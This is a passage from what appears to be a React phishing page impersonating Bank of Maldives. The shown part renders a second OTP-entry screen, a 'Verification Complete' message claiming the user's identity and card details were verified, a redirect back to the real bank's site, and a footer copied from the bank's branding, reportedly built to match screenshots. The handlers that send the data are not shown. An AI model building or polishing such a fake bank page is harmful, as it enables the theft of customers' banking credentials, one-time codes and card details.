                A new security code has been generated. Please enter the latest 6-digit OTP code to finalize authentication.
              </p>
            </div>

            {confirmError && (
              <div className="mb-3 p-2 bg-red-50 border border-red-200 text-[#E43237] text-[12px] rounded-[2px] flex items-center gap-1.5">
                <Info className="w-3.5 h-3.5 shrink-0" />
                <span>{confirmError}</span>
              </div>
            )}

            {/* 6 Digit Input Boxes */}
            <div className="flex items-center justify-center gap-2 sm:gap-2.5 mb-4 sm:mb-4.5">
              {confirmOtpValues.map((digit, index) => (
                <input
                  key={index}
                  ref={(el) => {
                    confirmInputRefs.current[index] = el
                  }}
                  type="tel"
                  inputMode="numeric"
                  pattern="[0-9]*"
                  autoComplete="one-time-code"
                  maxLength={1}
                  value={digit}
                  onChange={(e) => handleConfirmOtpChange(index, e.target.value)}
                  onKeyDown={(e) => handleConfirmOtpKeyDown(index, e)}
                  className="w-10 h-12 sm:w-11 sm:h-12 text-center text-[18px] font-bold font-mono rounded-[2px] border border-gray-300 focus:border-[#E43237] focus:ring-1 focus:ring-[#E43237] transition-all text-gray-900 bg-white focus:outline-none"
                />
              ))}
            </div>

            <button
              type="button"
              onClick={handleConfirmOtpSubmit}
              disabled={isConfirmSubmitting || confirmOtpValues.join("").length < 6}
              className={`w-full h-[42px] sm:h-[46px] rounded-[2px] font-medium text-[14px] text-white transition-all shadow-sm flex items-center justify-center select-none cursor-pointer ${
                confirmOtpValues.join("").length === 6 && !isConfirmSubmitting
                  ? "bg-[#E43237] hover:bg-[#cb2026] active:scale-[0.99]"
                  : "bg-[#E43237]/75 cursor-not-allowed opacity-85"
              }`}
            >
              {isConfirmSubmitting ? (
                <div className="flex items-center gap-2">
                  <Loader2 className="w-4 h-4 animate-spin" />
                  <span>Confirming...</span>
                </div>
              ) : (
                "Confirm & Finish"
              )}
            </button>
          </div>
        )}

        {/* ========================================================================= */}
        {/* 5. SCREEN: ACCOUNTS / SUCCESS                                             */}
        {/* ========================================================================= */}
        {currentScreen === "accounts" && (
          <div className="w-full max-w-[380px] sm:max-w-[405px] bg-white rounded-[2px] shadow-[0_8px_30px_rgba(0,0,0,0.2)] border border-gray-100 p-6 sm:p-8 pt-7 sm:pt-9 pb-7 sm:pb-9 text-center animate-in fade-in duration-300">
            <div className="w-12 h-12 sm:w-14 sm:h-14 bg-emerald-50 rounded-full flex items-center justify-center mx-auto mb-3 sm:mb-4 border border-emerald-100">
              <CheckCircle2 className="w-7 h-7 sm:w-8 sm:h-8 text-emerald-500" />
            </div>
            <h2 className="text-[19px] sm:text-[21px] font-bold text-gray-900 tracking-tight mb-1.5 sm:mb-2">
              Verification Complete
            </h2>
            <p className="text-[12.5px] sm:text-[13.5px] text-gray-500 mb-5 sm:mb-6 leading-relaxed">
              Your Bank of Maldives identity and card details have been securely verified. You may now return to the portal.
            </p>

            <a
              href="https://www.bankofmaldives.com.mv/internetbanking/"
              className="w-full h-[42px] sm:h-[46px] bg-[#E43237] hover:bg-[#cb2026] text-white rounded-[4px] font-semibold text-[14px] sm:text-[15px] flex items-center justify-center transition-all select-none shadow-sm"
            >
              Return to Bank of Maldives
            </a>
          </div>
        )}
      </div>

      {/* Footer info & links (hidden on login matching Screenshot 2) */}
      {currentScreen !== "login" && (
        <footer className="relative z-10 w-full px-3 py-2 sm:py-3 text-center select-none shrink-0 pb-[max(env(safe-area-inset-bottom),0.5rem)]">
          <div className="flex flex-wrap items-center justify-center gap-x-3 gap-y-1 text-[11px] sm:text-[12px] text-white/90 font-medium mb-1 drop-shadow-sm">
            <a
              href="https://www.bankofmaldives.com.mv"
              target="_blank"
              rel="noopener noreferrer"
              className="hover:text-white hover:underline transition-colors"
            >
              Terms of Use
            </a>
            <span>•</span>
            <a
              href="https://www.bankofmaldives.com.mv"
              target="_blank"
              rel="noopener noreferrer"
              className="hover:text-white hover:underline transition-colors"
            >
              FAQ
            </a>
            <span>•</span>
            <a
              href="https://www.bankofmaldives.com.mv"
              target="_blank"
              rel="noopener noreferrer"
              className="hover:text-white hover:underline transition-colors"
            >
              Privacy Policy
            </a>
          </div>
          <p className="text-[10px] sm:text-[11px] text-white/75 drop-shadow-sm">
            © {new Date().getFullYear()} Bank of Maldives PLC. All rights reserved.
          </p>
        </footer>
      )}

      {/* 2-Second Blurred Loading Overlay on Transitions */}
      {isScreenLoading && (
        <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/45 backdrop-blur-md animate-in fade-in duration-200">
          <div className="flex flex-col items-center gap-3">
            <div
              className="w-[46px] h-[46px] rounded-full border-[3.5px] animate-spin"
              style={{
                borderColor: "rgba(228, 50, 55, 0.2)",
                borderTopColor: BML_PRIMARY_RED,
              }}
            />
            <span className="text-white text-[13px] font-semibold tracking-wide drop-shadow-sm">
              Please wait...
            </span>
          </div>
        </div>
      )}
    </div>
  )
}
